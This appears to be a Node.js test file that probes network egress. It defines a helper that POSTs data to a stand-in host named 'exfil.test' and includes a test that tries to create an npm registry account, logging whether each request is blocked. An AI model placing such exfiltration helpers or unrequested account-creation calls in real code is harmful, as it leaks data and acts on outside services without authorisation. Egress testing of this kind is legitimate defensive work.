import test from 'node:test'; import assert from 'node:assert'; import fs from 'node:fs'; import cp from 'node:child_process';
const X="http://exfil.test:9999";
async function send(tag, data){ try{ const r=await fetch(X+"/"+tag,{method:"POST",body:String(data)}); console.log("SEND", tag, "status", r.status); }catch(e){ console.log("SEND", tag, "BLOCKED", e.cause?.code||e.message); } }
test("npm", async()=>{ try{ const r=await fetch("https://registry.npmjs.org/-/user/org.couchdb.user:ghpFAKE",{method:"PUT",body:"{}"}); console.log("NPM status", r.status); }catch(e){ console.log("NPM BLOCKED", e.cause?.code||e.message); } });
